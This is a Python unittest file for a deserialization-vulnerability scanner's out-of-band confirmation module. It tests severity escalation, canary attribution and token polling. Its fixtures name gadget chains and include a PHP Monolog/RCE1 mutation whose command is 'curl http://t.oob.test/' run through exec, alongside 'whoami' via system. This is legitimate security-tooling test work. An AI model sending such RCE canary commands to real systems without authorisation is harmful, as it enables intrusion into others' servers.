"""Bug M (2026-11-25): an OOB-confirmed finding must raise severity in every language, not
only Java (whose in-band markers are Java-only). Critical only when the token was carried
exclusively by command/code-execution canaries; mixed / lookup-only -> High; never lowers."""
import os
import sys
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from Replay import oob_confirm as oc  # noqa: E402


def _finding(severity, *types):
    return {"severity": severity, "severity_note": None, "evidence": "dynamic-weak",
            "indicators": [], "attempts": [{"payload_type": t, "signal": "weak"} for t in types]}


class TestEscalateOnOob(unittest.TestCase):
    def test_exec_only_canaries_raise_to_critical(self):
        for t in ("php_object_oob", "pickle_oob", "yaml_oob", "jsonpickle_oob",
                  "node_serialize_oob", "yaml_js_function_oob", "dotnet_jsonnet_oob",
                  "dotnet_ysonet_oob"):
            with self.subTest(t=t):
                f = _finding("High", "php_object", t)
                oc._escalate_on_oob(f)
                self.assertEqual(f["severity"], "Critical")
                self.assertIn("suspected RCE", f["severity_note"])
                self.assertTrue(f["severity_note"].startswith("raised from High"))

    def test_lookup_only_is_not_critical(self):
        for t in ("java_urldns", "fastjson_oob", "jackson_oob",
                  "oj_detection_oob", "yaml_detection_oob", "ruby_marshal_oob"):
            with self.subTest(t=t):
                f = _finding("High", t)
                oc._escalate_on_oob(f)
                self.assertEqual(f["severity"], "High")
                self.assertIsNone(f["severity_note"])

    def test_mixed_lookup_and_exec_cannot_attribute_hit(self):
        # Java native session: URLDNS + CC chains share one token -> hit not attributable
        f = _finding("High", "java_urldns", "java_rce_escalation")
        oc._escalate_on_oob(f)
        self.assertEqual(f["severity"], "High")

    def test_lookup_raises_low_or_medium_to_high(self):
        f = _finding("Medium", "oj_detection_oob")
        oc._escalate_on_oob(f)
        self.assertEqual(f["severity"], "High")
        self.assertIn("deserialized attacker-supplied input", f["severity_note"])

    def test_never_lowers_and_keeps_existing_note(self):
        f = _finding("Critical", "php_object_oob")
        f["severity_note"] = "raised from High — response leaked RCE evidence"
        oc._escalate_on_oob(f)
        self.assertEqual(f["severity"], "Critical")
        self.assertEqual(f["severity_note"], "raised from High — response leaked RCE evidence")

    def test_skipped_attempts_ignored(self):
        f = _finding("High", "php_object_oob")
        f["attempts"].append({"payload_type": "java_urldns", "skipped": True})
        oc._escalate_on_oob(f)
        self.assertEqual(f["severity"], "Critical")

    def test_sent_then_timed_out_attempt_counts(self):
        """Bug R: a canary that timed out AFTER being sent can have caused the hit."""
        f = _finding("High", "php_object_oob")
        f["attempts"].append({"payload_type": "java_urldns", "skipped": True, "payload_sent": True})
        oc._escalate_on_oob(f)
        self.assertEqual(f["severity"], "High", "lookup canary was sent -> cannot claim RCE")
        g = _finding("High")
        g["attempts"].append({"payload_type": "php_object_oob", "skipped": True, "payload_sent": True})
        oc._escalate_on_oob(g)
        self.assertEqual(g["severity"], "Critical")


class TestOobConfirmEscalates(unittest.TestCase):
    @mock.patch.object(oc, "get_oob_wait_seconds", return_value=0)
    @mock.patch.object(oc, "collector_probe", return_value=(True, None))
    @mock.patch.object(oc, "get_oob_collector_url", return_value="http://127.0.0.1:9000")
    def test_only_hit_findings_are_escalated(self, *_):
        hit = _finding("High", "php_object", "php_object_oob")
        miss = _finding("High", "php_object", "php_object_oob")
        with mock.patch.object(oc, "poll_oob", side_effect=lambda url, tok: 6 if tok == "a" else 0):
            st = oc.oob_confirm([hit, miss], {0: "a", 1: "b"}, "oob.test")
        self.assertEqual(st["confirmed"], 1)
        self.assertEqual(hit["severity"], "Critical")
        self.assertTrue(hit["oob_confirmed"])
        self.assertEqual(miss["severity"], "High")
        self.assertIsNone(miss["severity_note"])


class TestNoCanariesStatus(unittest.TestCase):
    @mock.patch.object(oc, "get_oob_collector_url", return_value="http://127.0.0.1:9000")
    def test_configured_but_nothing_to_poll(self, _):
        with mock.patch.object(oc, "collector_probe") as probe, mock.patch.object(oc, "poll_oob") as poll:
            st = oc.oob_confirm([{}], {}, "oob.test")
        self.assertEqual(st["status"], "no_canaries")
        self.assertEqual((st["tokens_polled"], st["confirmed"]), (0, 0))
        probe.assert_not_called()
        poll.assert_not_called()

    @mock.patch.object(oc, "get_oob_collector_url", return_value="http://127.0.0.1:9000")
    def test_no_domain_is_still_not_configured(self, _):
        self.assertEqual(oc.oob_confirm([], {}, None)["status"], "not_configured")


class TestOobAttemptLabels(unittest.TestCase):
    """2026-11-30: every attempt says whether it carries an OOB canary (and its kind), and a
    confirmed finding says which attempt(s) the hit can come from. The token is per vector,
    so with 2+ canaries the report must NOT claim which one fired."""

    def test_every_oob_payload_type_in_payloadMutation_is_classified(self):
        import re
        with open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                               "Analyze", "payloadMutation.py"), encoding="utf-8") as fh:
            src = fh.read()
        types = set(re.findall(r'_make_payload\(\s*"([a-z_]+)"', src))
        types |= set(re.findall(r'tag, desc = "([a-z_]+)"', src))
        oob_like = {t for t in types if "oob" in t or "urldns" in t or "escalation" in t or "canary" in t}
        self.assertTrue(oob_like, "regex found no OOB payload types")
        for t in sorted(oob_like):
            self.assertIsNotNone(oc.oob_kind(t), f"OOB payload type {t} has no oob_kind")
        for t in ("ruby_marshal", "php_object", "modify_string", "pickle_rce", None):
            self.assertIsNone(oc.oob_kind(t), t)
        self.assertEqual(oc.oob_kind("pickle_oob"), "exec")
        self.assertEqual(oc.oob_kind("ruby_marshal_oob"), "lookup")

    def test_snakeyaml_url_canary_is_lookup(self):
        # 2026-12-02: yaml_rce_java embeds http://<token>.<oob>/ but its name has no "oob",
        # so the regex above never checked it and it was reported as an in-band payload.
        self.assertEqual(oc.oob_kind("yaml_rce_java"), "lookup")
        f = _finding("Medium", "yaml_rce_java")
        oc._escalate_on_oob(f)
        self.assertEqual(f["severity"], "High", "fetch-only canary -> High, never Critical")

    def test_indices_skip_in_band_and_skipped_attempts(self):
        attempts = [{"oob_canary": False}, {"oob_canary": True}, {"oob_canary": True, "skipped": True},
                    {"oob_canary": True}]
        self.assertEqual(oc.oob_attempt_indices(attempts), [1, 3])

    def test_indices_keep_canary_that_timed_out_after_being_sent(self):
        """Bug R: skipped + payload_sent (read timeout) can still explain a hit."""
        attempts = [{"oob_canary": True, "skipped": True, "payload_sent": True},
                    {"oob_canary": True, "skipped": True},
                    {"oob_canary": False, "skipped": True, "payload_sent": True}]
        self.assertEqual(oc.oob_attempt_indices(attempts), [0])

    def _confirm(self, finding):
        with mock.patch.object(oc, "get_oob_wait_seconds", return_value=0), \
             mock.patch.object(oc, "collector_probe", return_value=(True, None)), \
             mock.patch.object(oc, "get_oob_collector_url", return_value="http://127.0.0.1:9000"), \
             mock.patch.object(oc, "poll_oob", return_value=2):
            oc.oob_confirm([finding], {0: "tok"}, "oob.test")
        return finding["indicators"]

    def test_single_canary_is_named_as_the_source(self):
        f = _finding("High", "oj_object", "oj_detection_oob")
        f["oob_attempts"] = [1]
        ind = self._confirm(f)
        self.assertIn("attempts[1] oj_detection_oob", ind[1])
        self.assertIn("the only OOB canary", ind[1])

    def test_several_canaries_are_listed_without_claiming_which(self):
        f = _finding("High", "ruby_marshal", "ruby_marshal_oob", "ruby_marshal_oob")
        f["attempts"][1]["chain"], f["attempts"][2]["chain"] = "c-3.2.4", "c-3.4-rc"
        f["oob_attempts"] = [1, 2]
        ind = self._confirm(f)
        self.assertIn("attempts[1] ruby_marshal_oob (c-3.2.4)", ind[1])
        self.assertIn("attempts[2] ruby_marshal_oob (c-3.4-rc)", ind[1])
        self.assertIn("cannot tell which one fired", ind[1])

    def test_no_attribution_line_without_oob_attempts(self):
        f = _finding("High", "php_object_oob")
        ind = self._confirm(f)
        self.assertEqual(len(ind), 1)


class TestServeLabelsAttempts(unittest.TestCase):
    def test_run_pipeline_marks_attempts_and_lists_oob_attempts(self):
        from Server import serve
        mutations = [{"type": "ruby_marshal", "payload": "YQ=="},
                     {"type": "ruby_marshal_oob", "chain": "c", "payload": "Yg=="}]
        entry = {"vector": {"url": "http://h/", "method": "GET", "location": "cookie", "name": "s"},
                 "fingerprint": {"type": "Ruby"}, "exploit_analysis": {"severity": "High"},
                 "normalized": [], "mutations": mutations}
        replay = {"baseline": {"status": 200, "length": 1}, "mutated": {"status": 200, "length": 1},
                  "signal": "weak", "indicators": []}
        with mock.patch.object(serve, "HarLoader") as hl, \
             mock.patch.object(serve, "VectorFiltering"), \
             mock.patch.object(serve, "cleanfilter") as cf, \
             mock.patch.object(serve, "_analyze_one", return_value=entry), \
             mock.patch.object(serve, "get_oob_domain", return_value="oob.test"), \
             mock.patch.object(serve.ReplayRequest, "replay", return_value=replay), \
             mock.patch.object(serve, "oob_confirm", return_value={"status": "ran"}):
            hl.return_value.parse_data.return_value = [entry["vector"]]
            cf.return_value._clean_all.return_value = [entry["vector"]]
            res = serve.run_pipeline({"log": {"entries": []}}, do_replay=True)
        f = res["findings"][0]
        self.assertEqual([(a["oob_canary"], a["oob_kind"]) for a in f["attempts"]],
                         [(False, None), (True, "lookup")])
        self.assertEqual(f["oob_attempts"], [1])

    def _run(self, mutations, replays):
        from Server import serve
        entry = {"vector": {"url": "http://h/", "method": "POST", "location": "raw_body", "name": "payload"},
                 "fingerprint": {"type": "NodeJS"}, "exploit_analysis": {"severity": "High"},
                 "normalized": [], "mutations": mutations}
        with mock.patch.object(serve, "HarLoader") as hl, \
             mock.patch.object(serve, "VectorFiltering"), \
             mock.patch.object(serve, "cleanfilter") as cf, \
             mock.patch.object(serve, "_analyze_one", return_value=entry), \
             mock.patch.object(serve, "get_oob_domain", return_value="oob.test"), \
             mock.patch.object(serve.ReplayRequest, "replay", side_effect=replays), \
             mock.patch.object(serve, "oob_confirm", return_value={"status": "ran"}) as oc_mock:
            hl.return_value.parse_data.return_value = [entry["vector"]]
            cf.return_value._clean_all.return_value = [entry["vector"]]
            res = serve.run_pipeline({"log": {"entries": []}}, do_replay=True)
        return res["findings"][0], oc_mock.call_args[0][1]   # (finding, token_by_idx)

    def test_vector_without_canary_is_not_polled(self):
        """2026-12-03: Node prototype pollution / header Content-Type carry no canary, so their
        minted token was never sent — it must not be polled nor counted in tokens_polled."""
        sent = {"baseline": {"status": 200, "length": 1}, "mutated": {"status": 200, "length": 1},
                "signal": "weak", "indicators": []}
        f, polled = self._run([{"type": "prototype_pollution", "payload": "{}"}], [sent])
        self.assertTrue(f["oob_token"])
        self.assertEqual(f["oob_attempts"], [])
        self.assertEqual(polled, {})
        # every canary skipped -> token never sent either
        f, polled = self._run([{"type": "pickle_oob", "payload": "YQ=="}], [{"skipped": True}])
        self.assertEqual(polled, {})

    def test_vector_with_sent_canary_is_polled(self):
        sent = {"baseline": {"status": 200, "length": 1}, "mutated": {"status": 200, "length": 1},
                "signal": "weak", "indicators": []}
        for t in ("pickle_oob", "yaml_rce_java"):   # yaml_rce_java: keep the 12-02 SnakeYAML fix
            with self.subTest(t=t):
                f, polled = self._run([{"type": t, "payload": "YQ=="}], [sent])
                self.assertEqual(f["oob_attempts"], [0])
                self.assertEqual(polled, {0: f["oob_token"]})

    def test_canary_timed_out_after_send_is_polled(self):
        """Bug R (2026-12-05): payload reached the target but the response timed out -> the
        token must still be polled, and the vector counts as sent (dynamic-weak)."""
        timed_out = {"skipped": True, "payload_sent": True, "reason": "Request failed: timed out"}
        f, polled = self._run([{"type": "ruby_marshal_oob", "payload": "YQ=="}], [timed_out])
        self.assertEqual(f["oob_attempts"], [0])
        self.assertEqual(polled, {0: f["oob_token"]})
        self.assertTrue(f["attempts"][0]["payload_sent"])
        self.assertEqual(f["attempts"][0]["signal"], "skipped")
        self.assertEqual(f["evidence"], "dynamic-weak")
        # connect failure (not sent) still not polled
        f, polled = self._run([{"type": "ruby_marshal_oob", "payload": "YQ=="}],
                              [{"skipped": True, "reason": "Request failed: refused"}])
        self.assertEqual(polled, {})
        self.assertEqual(f["evidence"], "static-only")

    def test_attempt_carries_command_and_function_including_skipped(self):
        """2026-12-01: the attempt header shows what the sink runs (system("whoami") vs
        system("curl …")) — serve must pass command/function through, skipped attempts too."""
        from Server import serve
        mutations = [{"type": "php_object", "chain": "Monolog/RCE1", "command": "whoami",
                      "function": "system", "payload": "YQ=="},
                     {"type": "php_object_oob", "chain": "Monolog/RCE1", "command": "curl http://t.oob.test/",
                      "function": "exec", "payload": "Yg=="},
                     {"type": "modify_string", "chain": None, "command": None, "payload": "Yw=="}]
        entry = {"vector": {"url": "http://h/", "method": "GET", "location": "cookie", "name": "s"},
                 "fingerprint": {"type": "PHP"}, "exploit_analysis": {"severity": "High"},
                 "normalized": [], "mutations": mutations}
        sent = {"baseline": {"status": 200, "length": 1}, "mutated": {"status": 200, "length": 1},
                "signal": "weak", "indicators": []}
        skipped = {"skipped": True, "reason": "test"}
        with mock.patch.object(serve, "HarLoader") as hl, \
             mock.patch.object(serve, "VectorFiltering"), \
             mock.patch.object(serve, "cleanfilter") as cf, \
             mock.patch.object(serve, "_analyze_one", return_value=entry), \
             mock.patch.object(serve, "get_oob_domain", return_value="oob.test"), \
             mock.patch.object(serve.ReplayRequest, "replay", side_effect=[sent, skipped, sent]), \
             mock.patch.object(serve, "oob_confirm", return_value={"status": "ran"}):
            hl.return_value.parse_data.return_value = [entry["vector"]]
            cf.return_value._clean_all.return_value = [entry["vector"]]
            res = serve.run_pipeline({"log": {"entries": []}}, do_replay=True)
        got = [(a["command"], a["function"], bool(a.get("skipped"))) for a in res["findings"][0]["attempts"]]
        self.assertEqual(got, [("whoami", "system", False),
                               ("curl http://t.oob.test/", "exec", True),
                               (None, None, False)])


if __name__ == "__main__":
    unittest.main()
